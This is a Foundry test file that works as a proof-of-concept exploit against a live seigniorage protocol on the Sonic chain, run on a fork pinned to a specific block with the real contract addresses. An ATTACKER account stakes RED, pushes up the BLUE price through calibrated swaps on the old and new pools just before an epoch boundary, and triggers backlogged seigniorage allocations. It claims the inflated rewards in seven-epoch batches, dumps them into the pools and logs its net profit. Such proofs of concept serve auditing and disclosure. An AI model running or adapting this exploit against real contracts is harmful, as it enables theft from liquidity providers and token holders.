// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";

interface IERC20E {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IWETHE is IERC20E { function deposit() external payable; function withdraw(uint256) external; }
interface IPairE {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256, uint256, address, bytes calldata) external;
}
interface IOldPairE is IPairE { function getAmountOut(uint256, address) external view returns (uint256); }
interface IOracleE {
    function update() external;
    function nextEpochPoint() external view returns (uint256);
    function consult(address, uint256) external view returns (uint144);
}
interface ITreasuryE {
    function allocateSeigniorage() external;
    function epoch() external view returns (uint256);
    function nextEpochPoint() external view returns (uint256);
    function getPegTokenPrice(address) external view returns (uint256);
}
interface IBoardroomE {
    function stake(uint256) external;
    function requestWithdraw(uint256) external;
    function finalizeWithdraw() external;
    function claimReward() external;
    function claimRewardWithOption(uint256) external payable;
    function claimVestedReward(address) external;
    function earned(address, address) external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
}

contract ColorsFinalTest is Test {
    IWETHE constant wS = IWETHE(0x039e2fB66102314Ce7b64Ce5Ce3E5183bc94aD38);
    IERC20E constant GREEN = IERC20E(0xd1F4414c66E5e046635A179143820f4CBf0D3D3b);
    IERC20E constant BLUE = IERC20E(0x11adA83cDD4771D280457bEeA4Fd130F67F6ECC7);
    IERC20E constant RED = IERC20E(0xc52A41B03d1E5C68E9873EfFd29fDf71799C5eA0);
    IERC20E constant USDC = IERC20E(0x29219dd400f2Bf60E5a23d13Be72B486D4038894);
    IPairE constant BLUE_PAIR = IPairE(0x962408C1758a9Ec73d421e13A5a2B88FE4dAB02e);
    IPairE constant OLD_BLUE_PAIR = IPairE(0x1c474DA2D8642FD606043e38C11Ed4D172333a52);
    IPairE constant RED_PAIR = IPairE(0xB98eAa3f57C9C1671c4d7Fa9CBe846bd39dFF71A);
    IPairE constant GREEN_USDC_PAIR = IPairE(0x9F3e35fC18C93314A8D74bBC6c648d8EBDFFa8Cf);
    IPairE constant WS_USDC_PAIR = IPairE(0x6eB32C8dB5Ff2878acbCB6a1Ec5e301F60884dA4);
    IOracleE constant BLUE_ORACLE = IOracleE(0x06666C289c6166Dc2EedAA8dB42C4451aCe78238);
    ITreasuryE constant TREASURY = ITreasuryE(0xd8C33f436f3f14E424b3c61043c73c3365De20c2);
    IBoardroomE constant BOARDROOM = IBoardroomE(0x065442DD421D7bC6a1F6a193872882C61d159947);
    address constant ATTACKER = address(0xA11CE);

    uint256 constant PIN = 84578816;
    uint256 constant START_WS = 8000 ether;
    uint256 constant RED_SPEND = 55 ether;
    uint256 constant OLD_SPEND = 1980.565482683416182784 ether;
    uint256 constant NEW_SPEND = 4211.363418021636 ether; // target 2.60 post-spot

    uint256 B;

    function setUp() public {
        vm.createSelectFork(vm.envOr("RPC_URL", string("https://sonic-rpc.publicnode.com")), PIN);
        vm.deal(ATTACKER, 10000 ether);
        vm.startPrank(ATTACKER);
        wS.deposit{value: START_WS}();
        vm.stopPrank();
        B = ((block.timestamp / 28800) + 1) * 28800;
        emit log_named_uint("pin_block", PIN);
        emit log_named_uint("pin_timestamp", block.timestamp);
        emit log_named_uint("B", B);
        emit log_named_uint("seconds_to_B", B - block.timestamp);
    }

    function _swap(address pairAddr, address tokenIn, uint256 amtIn) internal returns (uint256 out) {
        IPairE pair = IPairE(pairAddr);
        (uint112 r0, uint112 r1, ) = pair.getReserves();
        address t0 = pair.token0();
        bool inIs0 = (t0 == tokenIn);
        (uint256 rIn, uint256 rOut) = inIs0 ? (uint256(r0), uint256(r1)) : (uint256(r1), uint256(r0));
        if (pairAddr == address(OLD_BLUE_PAIR)) {
            out = IOldPairE(pairAddr).getAmountOut(amtIn, tokenIn);
        } else {
            uint256 amtInWithFee = amtIn * 997;
            out = (amtInWithFee * rOut) / (rIn * 1000 + amtInWithFee);
        }
        IERC20E(tokenIn).transfer(pairAddr, amtIn);
        if (inIs0) pair.swap(0, out, ATTACKER, ""); else pair.swap(out, 0, ATTACKER, "");
    }

    function _sellBothPools(uint256 amount) internal returns (uint256 wSOut) {
        (uint112 a0, , ) = OLD_BLUE_PAIR.getReserves();
        (uint112 b0, , ) = BLUE_PAIR.getReserves();
        uint256 partOld = amount * uint256(a0) / (uint256(a0) + uint256(b0));
        uint256 partNew = amount - partOld;
        if (partOld > 0) wSOut += _swap(address(OLD_BLUE_PAIR), address(BLUE), partOld);
        if (partNew > 0) wSOut += _swap(address(BLUE_PAIR), address(BLUE), partNew);
    }

    function _unwindRed() internal returns (uint256 wSFromRed) {
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 1);
        vm.startPrank(ATTACKER);
        BOARDROOM.requestWithdraw(BOARDROOM.balanceOf(ATTACKER));
        vm.stopPrank();
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 1);
        vm.startPrank(ATTACKER);
        BOARDROOM.finalizeWithdraw();
        wSFromRed = _swap(address(RED_PAIR), address(RED), RED.balanceOf(ATTACKER));
        vm.stopPrank();
    }

    // Canonical 4s-ish block spacing around B: anchor at B-2, swaps at B+2, trigger at B+6.
    function _attack4s(uint256 oldSpend, uint256 newSpend) internal returns (uint256 calls) {
        vm.warp(B - 2);
        vm.roll(block.number + 1);
        vm.startPrank(ATTACKER);
        RED.approve(address(BOARDROOM), type(uint256).max);
        BLUE_ORACLE.update();
        _swap(address(RED_PAIR), address(wS), RED_SPEND);
        BOARDROOM.stake(RED.balanceOf(ATTACKER));
        vm.stopPrank();

        vm.warp(B + 2);
        vm.roll(block.number + 1);
        vm.startPrank(ATTACKER);
        if (oldSpend > 0) _swap(address(OLD_BLUE_PAIR), address(wS), oldSpend);
        _swap(address(BLUE_PAIR), address(wS), newSpend);
        vm.stopPrank();

        vm.warp(B + 6);
        vm.roll(block.number + 1);
        vm.prank(ATTACKER);
        TREASURY.allocateSeigniorage();
        calls = 1;
        // backlog allocations, one per block, 4s block step
        for (uint i = 0; i < 250; i++) {
            vm.roll(block.number + 1);
            vm.warp(block.timestamp + 4);
            if (TREASURY.nextEpochPoint() > block.timestamp) break;
            vm.prank(ATTACKER);
            TREASURY.allocateSeigniorage();
            calls++;
        }
    }

    function _claimBatch7Option1() internal returns (uint256 claims) {
        // after attack, epoch advanced by calls; claim in chunks <=7 epochs
        // Here we instead claim during attack? Need claim before epochTimerStart+8. We'll do separate function.
        claims = 0;
    }

    function test_canonical_4s_backlog_batch7_option1() public {
        // Do attack, claiming every 7 epochs to avoid 8-epoch burn window
        vm.warp(B - 2);
        vm.roll(block.number + 1);
        vm.startPrank(ATTACKER);
        RED.approve(address(BOARDROOM), type(uint256).max);
        BLUE_ORACLE.update();
        _swap(address(RED_PAIR), address(wS), RED_SPEND);
        BOARDROOM.stake(RED.balanceOf(ATTACKER));
        vm.stopPrank();

        vm.warp(B + 2);
        vm.roll(block.number + 1);
        vm.startPrank(ATTACKER);
        _swap(address(OLD_BLUE_PAIR), address(wS), OLD_SPEND);
        _swap(address(BLUE_PAIR), address(wS), NEW_SPEND);
        vm.stopPrank();

        uint256 calls;
        uint256 totalRewardGross;
        // trigger first allocation at B+6, then batches of 7
        for (uint chunk = 0; chunk < 40; chunk++) {
            for (uint j = 0; j < 7; j++) {
                vm.roll(block.number + 1);
                if (chunk == 0 && j == 0) {
                    vm.warp(B + 6);
                } else {
                    vm.warp(block.timestamp + 4);
                }
                if (TREASURY.nextEpochPoint() > block.timestamp) break;
                vm.prank(ATTACKER);
                TREASURY.allocateSeigniorage();
                calls++;
            }
            uint256 earned = BOARDROOM.earned(address(BLUE), ATTACKER);
            if (TREASURY.nextEpochPoint() > block.timestamp) {
                if (earned > 0) {
                    vm.prank(ATTACKER);
                    BOARDROOM.claimReward();
                    totalRewardGross += earned;
                }
                break;
            }
            if (earned > 0) {
                vm.prank(ATTACKER);
                BOARDROOM.claimReward();
                totalRewardGross += earned;
            }
        }
        emit log_named_uint("calls", calls);
        emit log_named_uint("treasury_epoch", TREASURY.epoch());
        emit log_named_uint("oracle_price_after", TREASURY.getPegTokenPrice(address(BLUE)));
        emit log_named_uint("reward_claimed_gross", totalRewardGross);
        emit log_named_uint("attacker_blue", BLUE.balanceOf(ATTACKER));
        emit log_named_uint("attacker_green_salary", GREEN.balanceOf(ATTACKER));
        emit log_named_uint("blue_supply", BLUE.totalSupply());
        emit log_named_uint("ws_balance_before_sell", wS.balanceOf(ATTACKER));

        vm.startPrank(ATTACKER);
        uint256 wSFromBlue = _sellBothPools(BLUE.balanceOf(ATTACKER));
        vm.stopPrank();
        emit log_named_uint("wS_from_blue", wSFromBlue);

        // sell GREEN salary to GREEN/USDC
        vm.startPrank(ATTACKER);
        uint256 greenBal = GREEN.balanceOf(ATTACKER);
        uint256 usdcFromGreen = greenBal > 0 ? _swap(address(GREEN_USDC_PAIR), address(GREEN), greenBal) : 0;
        vm.stopPrank();
        emit log_named_uint("usdc_from_green", usdcFromGreen);

        uint256 wSFromRed = _unwindRed();
        emit log_named_uint("wS_from_red", wSFromRed);
        uint256 finalWs = wS.balanceOf(ATTACKER);
        emit log_named_uint("final_ws", finalWs);
        emit log_named_int("net_ws", int256(finalWs) - int256(START_WS));
        emit log_named_uint("usdc_final", USDC.balanceOf(ATTACKER));
        // pools residual
        (uint112 o0, uint112 o1, ) = OLD_BLUE_PAIR.getReserves();
        (uint112 n0, uint112 n1, ) = BLUE_PAIR.getReserves();
        emit log_named_uint("old_pool_wS_residual", uint256(o0));
        emit log_named_uint("old_pool_blue_residual", uint256(o1));
        emit log_named_uint("new_pool_wS_residual", uint256(n0));
        emit log_named_uint("new_pool_blue_residual", uint256(n1));
    }

    // Baseline single expansion at fresh pin for comparison
    function test_single_expansion_option1() public {
        vm.warp(B - 2);
        vm.roll(block.number + 1);
        vm.startPrank(ATTACKER);
        RED.approve(address(BOARDROOM), type(uint256).max);
        BLUE_ORACLE.update();
        _swap(address(RED_PAIR), address(wS), RED_SPEND);
        BOARDROOM.stake(RED.balanceOf(ATTACKER));
        vm.stopPrank();
        vm.warp(B + 2);
        vm.roll(block.number + 1);
        vm.startPrank(ATTACKER);
        _swap(address(OLD_BLUE_PAIR), address(wS), OLD_SPEND);
        _swap(address(BLUE_PAIR), address(wS), NEW_SPEND);
        vm.stopPrank();
        vm.warp(B + 6);
        vm.roll(block.number + 1);
        vm.prank(ATTACKER);
        TREASURY.allocateSeigniorage();
        emit log_named_uint("oracle_price", TREASURY.getPegTokenPrice(address(BLUE)));
        emit log_named_uint("reward", BOARDROOM.earned(address(BLUE), ATTACKER));
        vm.prank(ATTACKER);
        BOARDROOM.claimReward();
        vm.startPrank(ATTACKER);
        uint256 wSFromBlue = _sellBothPools(BLUE.balanceOf(ATTACKER));
        vm.stopPrank();
        emit log_named_uint("wS_from_blue", wSFromBlue);
        uint256 wSFromRed = _unwindRed();
        emit log_named_uint("wS_from_red", wSFromRed);
        uint256 finalWs = wS.balanceOf(ATTACKER);
        emit log_named_uint("final_ws", finalWs);
        emit log_named_int("net_ws", int256(finalWs) - int256(START_WS));
    }

    function test_control_no_manipulation() public {
        vm.warp(B + 6);
        vm.roll(block.number + 1);
        uint256 before = BLUE.totalSupply();
        vm.prank(ATTACKER);
        TREASURY.allocateSeigniorage();
        emit log_named_uint("minted_control", BLUE.totalSupply() - before);
        emit log_named_uint("oracle_price_control", TREASURY.getPegTokenPrice(address(BLUE)));
        emit log_named_uint("epoch_control", TREASURY.epoch());
    }
}
